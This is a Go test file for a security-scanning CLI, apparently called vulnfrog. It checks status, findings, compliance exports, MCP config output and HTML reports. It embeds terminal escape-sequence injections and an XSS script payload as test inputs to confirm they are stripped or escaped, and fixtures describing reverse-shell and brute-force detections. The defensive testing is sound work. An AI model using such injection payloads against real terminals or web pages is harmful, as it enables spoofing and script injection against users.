	requireContains(t, out, "(run 'vulnfrog doctor' for diagnostics)")
	requireNotContains(t, out, " | airgap")

	hub.health.AirgapMode = true
	code, out, _ = h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, " | airgap  (run 'vulnfrog doctor' for diagnostics)")
}

func TestStatusLowSignalCallout(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Open Findings      CRITICAL 1   HIGH 2   MEDIUM 1   LOW 0   INFO 0")
	requireNotContains(t, out, "low-signal")

	hub.overview.FindingCounts = models.SeverityCounts{Critical: 1, High: 2, Medium: 3, Low: 4, Info: 1}
	code, out, _ = h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Open Findings      CRITICAL 1   HIGH 2   MEDIUM 3   LOW 4   INFO 1 (5 low-signal)")
}

func TestStatusEmptyFleetGuidance(t *testing.T) {
	hub := newTestHub(t)
	hub.hosts = nil
	hub.overview = models.FleetOverview{}
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "No servers enrolled yet:")
	requireContains(t, out, "Push over SSH:       vulnfrog enroll ssh user@host (requires a reachable https:// server URL)")
	requireContains(t, out, "Pull / zero-secret:  vulnfrog enroll command")
	sshGuide := strings.Index(out, "Push over SSH:       vulnfrog enroll ssh user@host")
	pullGuide := strings.Index(out, "vulnfrog enroll command")
	footer := strings.Index(out, "Server: ")
	if sshGuide < 0 || pullGuide < 0 || footer < 0 || !(sshGuide < pullGuide && pullGuide < footer) {
		t.Fatalf("unexpected empty fleet guidance ordering:\n%s", out)
	}
	requireNotContains(t, out, "Attack Paths")
	requireNotContains(t, out, "Open Findings")
	requireNotContains(t, out, "Top Priority Findings / Attack Paths")
}

func TestStatusSanitizesUntrustedFields(t *testing.T) {
	hub := newTestHub(t)
	hub.health.Mode = "prod\x1b[31m\x1b]0;x\x07mode"
	hub.health.LogDriver = "parquet\x1b[32m\x07"
	hub.overview.EvidenceConfidence = &models.EvidenceConfidence{
		Level:          models.EvidenceLevelDegraded,
		ObservedHosts:  2,
		TotalHosts:     3,
		AdvisoryStatus: models.AdvisoryStatusDegraded,
		Reasons:        []string{"reason\x1b[31m\x07one"},
	}
	hub.overview.TopToxicFindings = []models.Finding{{
		Hostname: "bad\x1b[35m\x1b]0;title\x07host",
		Severity: models.Severity("\x1b[31mhigh"),
		Title:    "Evil\x1b[2J\x1b[34mtitle",
	}}

	for _, tc := range []struct {
		name    string
		noColor bool
	}{
		{"no color", true},
		{"color enabled", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h := newCLI(t)
			h.app.noColor = tc.noColor
			base := []string{"--url", hub.url(), "--key", "test-key"}
			code, out, _ := h.run(append([]string{"status"}, base...)...)
			requireCode(t, code, 0)
			if strings.Contains(out, "\x07") || strings.Contains(out, "\x1b[31M") || strings.Contains(out, "\x1b[35m") || strings.Contains(out, "\x1b[34m") || strings.Contains(out, "\x1b[32m") {
				t.Fatalf("status output retained untrusted terminal escape: %q", out)
			}
			if tc.noColor && strings.Contains(out, "\x1b") {
				t.Fatalf("no-color status output retained ANSI escape: %q", out)
			}
			plain := stripANSI(out)
			requireContains(t, plain, "HIGH  badhost - Eviltitle")
			requireContains(t, plain, "reasonone")
			requireContains(t, plain, "(prodmode)")
			requireContains(t, plain, "logs: parquet  (run 'vulnfrog doctor' for diagnostics)")
			if !tc.noColor {
				requireContains(t, out, "\x1b[31mHIGH\x1b[0m  badhost - Eviltitle")
			}
		})
	}

	t.Run("server errors strip escapes", func(t *testing.T) {
		for _, failPath := range []string{"/api/v1/health", "/api/v1/overview"} {
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == failPath {
					w.WriteHeader(http.StatusInternalServerError)
					_, _ = w.Write([]byte(`{"error":"boom\u001b[31m\u001b]0;pwn\u0007err"}`))
					return
				}
				w.Header().Set("Content-Type", "application/json")
				_, _ = w.Write([]byte(`{"status":"ready","version":"0.21.0","mode":"standard"}`))
			}))
			t.Cleanup(srv.Close)

			h := newCLI(t)
			code, _, errOut := h.run("status", "--url", srv.URL, "--key", "test-key")
			if code == 0 {
				t.Fatalf("expected non-zero status exit on %s error", failPath)
			}
			if strings.ContainsAny(errOut, "\x1b\x07") {
				t.Fatalf("stderr for %s retained terminal escape: %q", failPath, errOut)
			}
			requireContains(t, errOut, "boomerr")
		}
	})
}

func TestStatusJSONSchemaUnchanged(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"status", "--json"}, base...)...)
	requireCode(t, code, 0)
	var payload map[string]json.RawMessage
	if err := json.Unmarshal([]byte(out), &payload); err != nil {
		t.Fatalf("decode status json: %v\n%s", err, out)
	}
	for _, key := range []string{"health", "overview", "compliance", "runtime", "version_drift"} {
		if _, ok := payload[key]; !ok {
			t.Errorf("missing json key %q in %s", key, out)
		}
	}
	if len(payload) != 5 {
		t.Fatalf("status json keys = %d, want 5: %s", len(payload), out)
	}
}

func TestHostsVersionDrift(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"hosts"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "AGENT")
	requireContains(t, out, "0.6.0")
	requireContains(t, out, "0.5.2 [DRIFT]")

	code, out, _ = h.run(append([]string{"hosts", "--filter", "drift"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "prod-api-2")
	requireContains(t, out, "1 hosts (drift)")
	requireNotContains(t, out, "db-internal")

	code, out, _ = h.run(append([]string{"hosts", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"server_version": "0.6.0"`)
	requireContains(t, out, `"agent_version": "0.5.2"`)
	requireContains(t, out, `"version_drift": true`)
}

func TestResolveFindingCommand(t *testing.T) {
	hub := newTestHub(t)
	now := time.Now().UTC()
	hub.findings = append(hub.findings,
		models.Finding{
			ID: "fnd_logs_resolve", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-logs-resolve", RuleID: "logs-ssh-bruteforce", Category: models.CategoryLogs,
			Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "SSH brute-force burst from 203.0.113.9", FirstSeenAt: now.Add(-48 * time.Hour), LastSeenAt: now.Add(-48 * time.Hour),
		},
		models.Finding{
			ID: "fnd_runtime_resolve", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-runtime-resolve", RuleID: "runtime.reverse_shell", Category: models.CategoryRuntime,
			Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
			Title: "Reverse shell detected", FirstSeenAt: now, LastSeenAt: now,
		},
	)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"resolve", "fnd_logs_resolve"}, base...)
	code, out, errOut := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Resolved fnd_logs_resolve (SSH brute-force burst from 203.0.113.9)")
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}
	if reqs := hub.requestsFor("/api/v1/findings/fnd_logs_resolve/resolve"); len(reqs) != 1 || reqs[0].Method != http.MethodPost {
		t.Fatalf("resolve requests = %+v", reqs)
	}

	args = append([]string{"resolve", "fnd_runtime", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	var jsonOut struct {
		OK      bool           `json:"ok"`
		Finding models.Finding `json:"finding"`
	}
	if err := json.Unmarshal([]byte(strings.TrimSpace(out)), &jsonOut); err != nil {
		t.Fatalf("decode resolve json: %v: %s", err, out)
	}
	if !jsonOut.OK || jsonOut.Finding.ID != "fnd_runtime_resolve" || jsonOut.Finding.Status != models.FindingStatusResolved {
		t.Fatalf("resolve json = %+v", jsonOut)
	}
	if reqs := hub.requestsFor("/api/v1/findings/fnd_runtime_resolve/resolve"); len(reqs) != 1 || reqs[0].Method != http.MethodPost {
		t.Fatalf("prefix resolve requests = %+v", reqs)
	}

	args = append([]string{"resolve", "fp-fw-003"}, base...)
	code, _, errOut = h.run(args...)
	requireCode(t, code, 1)
	requireContains(t, errOut, "cannot resolve finding")
	requireContains(t, errOut, "only event-driven findings")
}

func TestResolveFindingCommandDirectAndPrefixFallback(t *testing.T) {
	hub := newTestHub(t)
	now := time.Now().UTC()
	hub.findings = append(hub.findings,
		models.Finding{
			ID: "fnd_logs_direct", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-logs-direct", RuleID: "logs-ssh-bruteforce", Category: models.CategoryLogs,
			Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "Direct brute force", FirstSeenAt: now, LastSeenAt: now,
		},
		models.Finding{
			ID: "fnd_prefix_unique", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-prefix-unique", RuleID: "runtime.reverse_shell", Category: models.CategoryRuntime,
			Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
			Title: "Unique prefix runtime", FirstSeenAt: now, LastSeenAt: now,
		},
		models.Finding{
			ID: "fnd_ambig_alpha", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-ambig-1", RuleID: "logs-ssh-bruteforce", Category: models.CategoryLogs,
			Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "Ambiguous alpha", FirstSeenAt: now, LastSeenAt: now,
		},
		models.Finding{
			ID: "fnd_ambig_beta", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-ambig-2", RuleID: "logs-ssh-bruteforce", Category: models.CategoryLogs,
			Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "Ambiguous beta", FirstSeenAt: now, LastSeenAt: now,
		},
	)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"resolve", "fnd_logs_direct"}, base...)
	code, out, errOut := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Resolved fnd_logs_direct (Direct brute force)")
	if len(hub.requestsFor("/api/v1/findings")) != 0 {
		t.Fatalf("exact resolve listed findings: %+v", hub.requestsFor("/api/v1/findings"))
	}
	if errOut != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}

	args = append([]string{"resolve", "fnd_prefix_uni"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Resolved fnd_prefix_unique (Unique prefix runtime)")
	if reqs := hub.requestsFor("/api/v1/findings/fnd_prefix_uni/resolve"); len(reqs) != 1 {
		t.Fatalf("direct prefix attempt requests = %+v", reqs)
	}
	listReqs := hub.requestsFor("/api/v1/findings")
	if len(listReqs) != 1 || !strings.Contains(listReqs[0].RawQuery, "q=fnd_prefix_uni") {
		t.Fatalf("fallback list requests = %+v", listReqs)
	}

	args = append([]string{"resolve", "fnd_ambig_"}, base...)
	code, out, errOut = h.run(args...)
	requireCode(t, code, 2)
	requireContains(t, errOut, "ambiguous")
	requireContains(t, errOut, "fnd_ambig_alpha")
	requireContains(t, errOut, "fnd_ambig_beta")
	if strings.TrimSpace(out) != "" {
		t.Fatalf("unexpected stdout: %s", out)
	}
	hub.mu.Lock()
	for _, f := range hub.findings {
		if (f.ID == "fnd_ambig_alpha" || f.ID == "fnd_ambig_beta") && f.Status != models.FindingStatusOpen {
			hub.mu.Unlock()
			t.Fatalf("ambiguous prefix resolved %s: %+v", f.ID, f)
		}
	}
	hub.mu.Unlock()

	listBefore := len(hub.requestsFor("/api/v1/findings"))
	args = append([]string{"resolve", "fp-fw-003"}, base...)
	code, _, errOut = h.run(args...)
	requireCode(t, code, 1)
	requireContains(t, errOut, "cannot resolve finding")
	if len(hub.requestsFor("/api/v1/findings")) != listBefore {
		t.Fatalf("non-404 resolve error fell back to listing findings")
	}
}

func TestResolveFindingCommandRefusesTruncatedList(t *testing.T) {
	hub := newTestHub(t)
	now := time.Now().UTC()
	findings := make([]models.Finding, 0, 2000)
	for i := 0; i < 2000; i++ {
		id := fmt.Sprintf("fnd_cap_%04d", i)
		findings = append(findings, models.Finding{
			ID: id, WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-" + id, RuleID: "logs-ssh-bruteforce", Category: models.CategoryLogs,
			Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "Cap finding", FirstSeenAt: now, LastSeenAt: now,
		})
	}
	hub.findings = findings
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, errOut := h.run(append([]string{"resolve", "fnd_cap_"}, base...)...)
	requireCode(t, code, 1)
	if strings.TrimSpace(out) != "" {
		t.Fatalf("unexpected stdout: %s", out)
	}
	requireContains(t, errOut, "matched too many results")

	hub.mu.Lock()
	requests := append([]hubRequest(nil), hub.requests...)
	stillOpen := true
	for _, f := range hub.findings {
		if f.Status != models.FindingStatusOpen {
			stillOpen = false
		}
	}
	hub.mu.Unlock()
	if !stillOpen {
		t.Fatal("truncated prefix list resolved a finding")
	}
	resolvePosts := 0
	for _, req := range requests {
		if req.Method == http.MethodPost && strings.HasSuffix(req.Path, "/resolve") {
			resolvePosts++
			if req.Path != "/api/v1/findings/fnd_cap_/resolve" {
				t.Fatalf("unexpected resolve request %+v", req)
			}
		}
	}
	if resolvePosts != 1 {
		t.Fatalf("resolve POSTs = %d, want only the direct prefix attempt", resolvePosts)
	}
}

func TestResolveFindingSanitizesTerminalSequences(t *testing.T) {
	hub := newTestHub(t)
	now := time.Now().UTC()
	hub.findings = append(hub.findings, models.Finding{
		ID: "fnd_escape_title", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
		Fingerprint: "fp-escape-title", RuleID: "logs-ssh-bruteforce", Category: models.CategoryLogs,
		Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
		Title: "SSH \x1b]0;owned\x07burst\x1b[2J from 203.0.113.9", FirstSeenAt: now, LastSeenAt: now,
	})
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, errOut := h.run(append([]string{"resolve", "fnd_escape_title"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Resolved fnd_escape_title (SSH burst from 203.0.113.9)")
	requireNotContains(t, out, "\x1b]0;")
	requireNotContains(t, out, "owned")
	requireNotContains(t, out, "\x1b[2J")
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}
}

func TestFindingsCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"findings"}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "SSH root login enabled")
	requireContains(t, out, "CRITICAL")
	requireContains(t, out, "3 findings")

	args = append([]string{"findings", "--severity", "critical", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"count": 1`)

	args = append([]string{"finding", "fp-ssh"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "SSH root login enabled")
	requireContains(t, out, "AC-17")
	requireContains(t, out, "Set PermitRootLogin no")
	requireContains(t, out, "3 days")

	// Interspersed flags: one before and one after the positional fingerprint.
	args = append([]string{"suppress", "--reason", "accepted risk", "fp-ssh-root-001", "--ttl", "24h"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Suppressed fp-ssh-root-001 for 24h")
	requireContains(t, out, "accepted risk")
	var suppressBody struct {
		Fingerprint  string `json:"fingerprint"`
		Reason       string `json:"reason"`
		ExpiresHours int    `json:"expires_hours"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/findings/suppress"), &suppressBody); err != nil {
		t.Fatalf("decode suppress body: %v", err)
	}
	if suppressBody.Fingerprint != "fp-ssh-root-001" || suppressBody.Reason != "accepted risk" || suppressBody.ExpiresHours != 24 {
		t.Fatalf("suppress body = %+v", suppressBody)
	}

	args = append([]string{"unsuppress", "fp-ssh-root-001"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Unsuppressed fp-ssh-root-001")
	var unsuppressBody struct {
		Fingerprint string `json:"fingerprint"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/findings/unsuppress"), &unsuppressBody); err != nil {
		t.Fatalf("decode unsuppress body: %v", err)
	}
	if unsuppressBody.Fingerprint != "fp-ssh-root-001" {
		t.Fatalf("unsuppress fingerprint = %q", unsuppressBody.Fingerprint)
	}

	args = append([]string{"triage", "CVE-2024-6387"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "CVE-2024-6387")
	requireContains(t, out, "KEV:        YES")
	requireContains(t, out, "EPSS:")
	requireContains(t, out, "EXPLOITABLE NOW")
	requireContains(t, out, "INTERNAL ONLY")
	requireContains(t, out, "PRESENT MITIGATED")
	requireContains(t, out, "NOT AFFECTED")
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "db-internal")

	inventory := []struct {
		kind string
		want []string
	}{
		{"packages", []string{"openssh-server", "9.6p1", "Total: 1 packages"}},
		{"containers", []string{"nginx-proxy", "nginx:1.27", "Total: 1 containers"}},
		{"services", []string{"sshd.service", "Total: 1 services"}},
	}
	for _, tc := range inventory {
		args = append([]string{"inventory", tc.kind}, base...)
		code, out, _ = h.run(args...)
		requireCode(t, code, 0)
		for _, want := range tc.want {
			requireContains(t, out, want)
		}
	}

	args = append([]string{"inventory", "packages", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"total": 1`)
}

func TestOpsCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"compliance"}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Compliance Readiness")
	requireContains(t, out, "fedramp_moderate")
	requireContains(t, out, "86%")
	requireContains(t, out, "NIST 800-53 Rev 5 Control Families")
	requireContains(t, out, "Access Control")
	requireContains(t, out, "Assessment status")
	requireContains(t, out, "partial_evidence")
	requireContains(t, out, "Observed hosts")
	requireContains(t, out, "2/3 (66.7%)")
	requireContains(t, out, "Unknown controls")
	requireContains(t, out, "POAM-2024-001")
	requireContains(t, out, "Host Compliance Matrix")
	requireContains(t, out, "OVERDUE")

	args = append([]string{"compliance", "summary", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"readiness_score": 86`)

	poamPath := filepath.Join(t.TempDir(), "poam.csv")
	if err := os.WriteFile(poamPath, []byte("stale\n"), 0o644); err != nil {
		t.Fatalf("seed poam: %v", err)
	}
	args = append([]string{"compliance", "poam", "--out", poamPath}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "poam_csv")
	data, err := os.ReadFile(poamPath)
	if err != nil {
		t.Fatalf("read poam: %v", err)
	}
	if string(data) != string(hub.poamCSV) {
		t.Fatalf("poam file = %q, want %q", data, hub.poamCSV)
	}
	poamInfo, err := os.Stat(poamPath)
	if err != nil {
		t.Fatalf("stat poam: %v", err)
	}
	if perm := poamInfo.Mode().Perm(); perm != 0o600 {
		t.Fatalf("poam permissions = %o, want 600", perm)
	}

	oscalPath := filepath.Join(t.TempDir(), "oscal.json")
	args = append([]string{"compliance", "oscal", "--out", oscalPath}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "oscal")
	data, err = os.ReadFile(oscalPath)
	if err != nil {
		t.Fatalf("read oscal: %v", err)
	}
	requireContains(t, string(data), "assessment-results")

	args = append([]string{"compliance", "poam"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	if out != string(hub.poamCSV) {
		t.Fatalf("stdout poam = %q, want %q", out, hub.poamCSV)
	}

	args = append([]string{"logs"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "Failed password for root")
	requireContains(t, out, "Archive: driver=parquet")
	requireContains(t, out, "events=1/42")
	requireContains(t, out, "partitions=3")
	requireContains(t, out, "disk=2 KiB")

	args = append([]string{"logs", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"total": 42`)

	args = append([]string{"fim"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "FIM: hosts=2")
	requireContains(t, out, "/etc/ld.so.preload")
	requireContains(t, out, "alert")
	requireContains(t, out, "fim_content_changed")

	args = append([]string{"fim", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"monitored_files": 4`)

	args = append([]string{"runtime"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Active Sensors: 1/3")
	requireContains(t, out, "T1059.004")
	requireContains(t, out, "Reverse shell")
	requireContains(t, out, "bash")
	requireContains(t, out, "203.0.113.9:4444")

	args = append([]string{"runtime", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"summary"`)
	requireContains(t, out, `"events"`)

	args = append([]string{"enroll", "create", "--label", "web-prod", "--ttl", "12h"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Enrollment token created")
	requireContains(t, out, "enr_new")
	requireContains(t, out, "web-prod")
	requireContains(t, out, "vfe_new")
	requireContains(t, out, "VULNFROG_ENROLL_TOKEN")
	requireContains(t, out, "install.sh")
	requireContains(t, out, "--pair")
	requireContains(t, out, "systemctl status vulnfrog-agent")
	requireContains(t, out, "AI Agent Enrollment Prompt")
	var createBody struct {
		Label      string `json:"label"`
		TTLMinutes int    `json:"ttl_minutes"`
		TTLHours   int    `json:"ttl_hours"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/enrollment-tokens"), &createBody); err != nil {
		t.Fatalf("decode create token body: %v", err)
	}
	if createBody.Label != "web-prod" || createBody.TTLMinutes != 720 || createBody.TTLHours != 0 {
		t.Fatalf("create token body = %+v", createBody)
	}

	args = append([]string{"enroll", "create", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"raw_token": "vfe_secret_raw_token"`)
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/enrollment-tokens"), &createBody); err != nil {
		t.Fatalf("decode default create token body: %v", err)
	}
	if createBody.TTLMinutes != 15 {
		t.Fatalf("default ttl_minutes = %d, want 15", createBody.TTLMinutes)
	}

	args = append([]string{"enroll", "list"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "used by db-internal")
	requireContains(t, out, "expired")
	requireContains(t, out, "active")
	requireContains(t, out, "vfe_used")

	args = append([]string{"enroll", "list", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"tokens"`)

	args = append([]string{"enroll"}, base...)
	code, _, _ = h.run(args...)
	requireCode(t, code, 2)

	args = append([]string{"enroll", "bogus"}, base...)
	code, _, _ = h.run(args...)
	requireCode(t, code, 2)

	args = []string{"mcp-config", "--client", "claude", "--url", "https://hub.example", "--key", "secret"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, `claude mcp add --transport http vulnfrog 'https://hub.example/mcp'`)
	requireNotContains(t, out, "Authorization")
	requireNotContains(t, out, "$VULNFROG_API_KEY")

	args = []string{"mcp-config", "--client", "claude", "--url", "https://hub.example", "--key", "secret", "--auth", "api-key"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, `claude mcp add --transport http vulnfrog 'https://hub.example/mcp' --header "Authorization: Bearer $VULNFROG_API_KEY"`)
	requireContains(t, out, "# Ensure VULNFROG_API_KEY is exported in your environment")
	requireNotContains(t, out, "Bearer secret")

	args = []string{"mcp-config", "--client", "codex", "--url", "https://hub.example"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "[mcp_servers.vulnfrog]")
	requireContains(t, out, `url = "https://hub.example/mcp"`)
	requireNotContains(t, out, "bearer_token_env_var")

	args = []string{"mcp-config", "--client", "codex", "--url", "https://hub.example", "--auth", "api-key"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, `bearer_token_env_var = "VULNFROG_API_KEY"`)

	args = []string{"mcp-config", "--client", "opencode", "--url", "https://hub.example", "--json"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"mcp_url": "https://hub.example/mcp"`)
	requireContains(t, out, `"auth": "oauth"`)
	var mcpOut struct {
		Client  string `json:"client"`
		Auth    string `json:"auth"`
		MCPURL  string `json:"mcp_url"`
		Snippet string `json:"snippet"`
	}
	if err := json.Unmarshal([]byte(out), &mcpOut); err != nil {
		t.Fatalf("decode mcp json: %v", err)
	}
	if mcpOut.Client != "opencode" || mcpOut.Auth != "oauth" || mcpOut.MCPURL != "https://hub.example/mcp" {
		t.Fatalf("mcp json = %+v", mcpOut)
	}
	requireContains(t, mcpOut.Snippet, `"type": "remote"`)
	requireContains(t, mcpOut.Snippet, `"enabled": true`)
	requireNotContains(t, mcpOut.Snippet, `"headers"`)

	args = []string{"mcp-config", "--client", "antigravity", "--url", "https://hub.example"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, `"url": "https://hub.example/mcp"`)
	requireContains(t, out, `"mcpServers"`)
	requireNotContains(t, out, `"headers"`)

	args = []string{"mcp-config", "--client", "pi", "--url", "https://hub.example"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, `"url": "https://hub.example/mcp"`)
	requireNotContains(t, out, `"headers"`)

	args = []string{"mcp-config", "--client", "pi", "--url", "https://hub.example", "--key", "secret", "--auth", "api-key"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, `"Authorization": "Bearer secret"`)

	// Unconfigured fallback keeps the template inspectable.
	args = []string{"mcp-config", "--client", "claude", "--json"}
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, `"mcp_url": "https://vulnfrog.example.com/mcp"`)
	requireContains(t, out, `"auth": "oauth"`)
	requireNotContains(t, out, "$VULNFROG_API_KEY")

	args = []string{"mcp-config", "--client", "claude", "--auth", "bogus"}
	code, _, _ = h.run(args...)
	requireCode(t, code, 2)

	args = append([]string{"mcp-config", "--client", "bogus"}, base...)
	code, _, _ = h.run(args...)
	requireCode(t, code, 2)
}

func TestReportHTML(t *testing.T) {
	hub := newTestHub(t)
	const payload = `<script>alert("xss")</script>`
	hub.injectXSS(payload)

	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	reportPath := filepath.Join(t.TempDir(), "report.html")
	args := append([]string{"report", "--out", reportPath}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Wrote executive report to")

	raw, err := os.ReadFile(reportPath)
	if err != nil {
		t.Fatalf("read report: %v", err)
	}
	html := string(raw)

	if !strings.HasPrefix(html, "<!DOCTYPE html>") {
		t.Fatalf("report does not start with <!DOCTYPE html>")
	}
	requireContains(t, html, "<title>Vulnfrog Executive Security &amp; Compliance Report</title>")
	requireContains(t, html, "Executive Security &amp; Compliance Report")
	requireContains(t, html, "Fleet Posture &amp; Trust Boundaries")
	requireContains(t, html, "Public Attack Surface &amp; Attack Paths")
	requireContains(t, html, "Open Security Findings")
	requireContains(t, html, "NIST 800-53 Rev 5 Compliance &amp; ConMon SLAs")
	requireContains(t, html, "Runtime eBPF Detections")
	_, printCSS, _ := strings.Cut(html, "@media print")
	requireContains(t, printCSS, "color-scheme:light")
	requireContains(t, html, "prefers-color-scheme: dark")
	requireNotContains(t, html, "theme-toggle")
	requireContains(t, html, "oklch(")

	// Fully offline: zero external references anywhere in the document.
	requireNotContains(t, html, "http://")
	requireNotContains(t, html, "https://")
	requireNotContains(t, html, "<link ")
	requireNotContains(t, strings.ToLower(html), "<script")
	requireNotContains(t, html, "<img ")

	// Adversarial payloads are escaped and never emitted raw.
	requireContains(t, html, "&lt;script&gt;")
	if n := strings.Count(html, "&lt;script&gt;"); n < 3 {
		t.Fatalf("escaped XSS payload appears %d times, want at least 3 (hostname, title, remediation)", n)
	}
	requireNotContains(t, html, `<script>alert(`)
	requireNotContains(t, html, `alert("xss")`)

	// stdout mode emits the same self-contained document.
	args = append([]string{"report"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	if !strings.HasPrefix(out, "<!DOCTYPE html>") {
		t.Fatalf("stdout report does not start with <!DOCTYPE html>")
	}

